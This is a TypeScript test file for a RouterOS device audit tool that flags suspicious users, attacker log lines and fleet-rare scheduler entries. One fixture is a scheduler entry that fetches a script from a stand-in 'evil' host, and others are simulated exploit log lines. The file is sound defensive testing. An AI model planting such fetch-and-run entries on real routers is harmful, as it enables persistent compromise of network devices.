import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { FakeRouterOs } from "../lib/routeros/fake-routeros.ts";
import { parseExportAdds } from "../lib/routeros/parse.ts";
import { type DeviceAudit, auditDevice, findIssues, parseAudit } from "./audit-devices.ts";
import { AUDIT_COMMANDS } from "./audit-ssh.ts";

const clean = {
  identity: "  name: nycmesh-227-omni\n",
  resource: "version: 6.49.18 (long-term)\n",
  users: ' 0   name=admin group=full address="" \n',
  log: "jan/02 03:04:05 system,info,account user admin logged in from 10.70.1.2 via ssh\n",
  scheduler:
    '# nov/06/2026 20:00:00 by RouterOS 6.49.18\n/system scheduler\nadd interval=1d name=nightly on-event="/system script run backup" policy=read\n',
  scripts: '/system script\nadd name=backup owner=admin source="/export file=x"\n',
  deviceMode: "bad command name device-mode (line 1 column 9)\n",
  services:
    ' 0   name=telnet port=23 address=""\n 1 X name=ftp port=21 address=""\n 2   name=ssh port=22 address=""\n 3   name=winbox port=8291 address=10.0.0.0/8\n',
  bandwidthServer: "  enabled: yes\n  authenticate: yes\n",
};
const audit = (nn: number, overrides: Partial<typeof clean> = {}) =>
  parseAudit({ host: `10.69.0.${nn}`, nn }, { ...clean, ...overrides });

describe("parseExportAdds", () => {
  it("joins wrapped lines and keeps quoted values whole", () => {
    const raw = [
      "# nov/06/2026 by RouterOS 6.49.18",
      "/system scheduler",
      'add interval=10s name=internet-watchdog on-event=":global pingFailCount\\',
      '    \\n:if ([:typeof \\$pingFailCount] = \\"nothing\\") do={\\',
      '    \\n}" policy=read start-time=startup',
      'add name=reboot on-event="/system reboot" policy=reboot start-date=feb/07/2024',
      '/system script add name=terse-style source=":put hi"',
    ].join("\n");
    const rows = parseExportAdds(raw);
    expect(rows.map((r) => r.name)).toEqual(["internet-watchdog", "reboot", "terse-style"]);
    expect(rows[0]["on-event"]).toBe(
      ':global pingFailCount\\n:if ([:typeof \\$pingFailCount] = \\"nothing\\") do={\\n}',
    );
    expect(rows[0].policy).toBe("read");
    expect(rows[1]["on-event"]).toBe("/system reboot");
    expect(rows[2].source).toBe(":put hi");
  });
});

describe("parseAudit", () => {
  it("reads a clean device", () => {
    expect(audit(227)).toMatchObject({
      identity: "nycmesh-227-omni",
      version: "6.49.18 (long-term)",
      users: [{ name: "admin", group: "full" }],
      suspiciousLog: [],
      logLines: 1,
      flagged: null,
      openServices: ["telnet", "ssh"],
      scheduler: [{ name: "nightly", onEvent: "/system script run backup" }],
      bandwidthServer: true,
    });
  });

  it("picks out the exploit's log lines and the attackers' addresses", () => {
    const log = [
      "sep/03 01:02:03 system,error,critical login failure for user -2 from 82.192.72.4 via ssh",
      "sep/03 01:02:04 system,info user ops added by ssh:-2@82.192.72.4",
      "sep/04 05:06:07 system,info,account user admin logged in from 103.102.31.18 via ssh",
      "sep/05 00:00:00 system,info,account user admin logged in from 10.70.1.2 via ssh",
    ].join("\n");
    expect(audit(1, { log }).suspiciousLog).toHaveLength(3);
  });

  it("reads RouterOS 7's flagged status", () => {
    expect(audit(1, { deviceMode: "  mode: enterprise\n  flagged: yes\n" }).flagged).toBe(true);
    expect(audit(1, { deviceMode: "  mode: enterprise\n  flagged: no\n" }).flagged).toBe(false);
  });
});

describe("findIssues", () => {
  const options = { knownUsers: ["admin", "nycmesh"], rareThreshold: 1 };

  it("flags the attackers' user and log lines as critical", () => {
    const bad = audit(5, {
      users: " 0   name=admin group=full\n 1   name=ops group=full\n 2   name=bob group=read\n",
      log: "sep/03 01:02:03 system,error,critical login failure for user -2 from 1.2.3.4 via ssh\n",
    });
    const findings = findIssues([audit(1), audit(2), bad], options);
    const critical = findings.filter((f) => f.severity === "critical");
    expect(critical.map((f) => f.nn)).toEqual([5, 5]);
    expect(critical[0].what).toMatch(/"ops"/);
    expect(findings.find((f) => f.what.includes('"bob"'))?.severity).toBe("review");
  });

  it("accepts the service accounts only in their own group", () => {
    const users = [
      " 0   name=admin group=full",
      " 1   name=oxidized group=oxidized-backup",
      " 2   name=mesh-automation group=mesh-automation-admin",
    ].join("\n");
    expect(findIssues([audit(1, { users })], options)).not.toContainEqual(
      expect.objectContaining({ severity: "review", what: expect.stringMatching(/user|account/) }),
    );
    const hijacked = audit(2, {
      users: " 0   name=admin group=full\n 1   name=mesh-automation group=full\n",
    });
    expect(findIssues([hijacked], options)).toContainEqual(
      expect.objectContaining({
        severity: "review",
        what: 'service account "mesh-automation" in group full, expected mesh-automation-admin',
      }),
    );
  });

  it("flags scheduler entries and scripts that are rare across the fleet", () => {
    const odd = audit(3, {
      scheduler: `${clean.scheduler}add interval=1h name=upd on-event="/tool fetch url=http://evil/x.rsc"\n`,
      scripts: '/system script\nadd name=backup owner=admin source="/export file=other"\n',
    });
    const findings = findIssues([audit(1), audit(2), odd], options).filter(
      (f) => f.severity === "review",
    );
    expect(findings.map((f) => f.what)).toEqual([
      'scheduler "upd" (on 1 device): /tool fetch url=http://evil/x.rsc',
      'script "backup" (this source on 1 device)',
    ]);
  });

  it("reports devices it couldn't reach", () => {
    const down = { ...audit(9), ok: false, error: "timeout" } as DeviceAudit;
    expect(findIssues([down], options)[0]).toMatchObject({
      severity: "review",
      what: "couldn't audit: timeout",
    });
  });
});

describe("auditDevice against a fake RouterOS", () => {
  const fake = new FakeRouterOs();
  beforeAll(async () => {
    fake.replies = {
      [AUDIT_COMMANDS.users]: clean.users,
      [AUDIT_COMMANDS.log]: clean.log,
      [AUDIT_COMMANDS.scheduler]: clean.scheduler,
      [AUDIT_COMMANDS.scripts]: clean.scripts,
      [AUDIT_COMMANDS.deviceMode]: clean.deviceMode,
      [AUDIT_COMMANDS.services]: clean.services,
      [AUDIT_COMMANDS.bandwidthServer]: clean.bandwidthServer,
    };
    await fake.listen();
  });
  afterAll(() => fake.close());

  it("reads everything with print commands only", async () => {
    const result = await auditDevice(
      { host: "10.69.2.27", nn: 227 },
      { username: "a", password: "pw" },
      fake.port,
      "127.0.0.1",
    );
    expect(result).toMatchObject({ ok: true, identity: "nycmesh-227-omni", host: "10.69.2.27" });
    expect(new Set(fake.commands)).toEqual(new Set(Object.values(AUDIT_COMMANDS)));
    expect(fake.sftpOps).toEqual([]);
  });
});
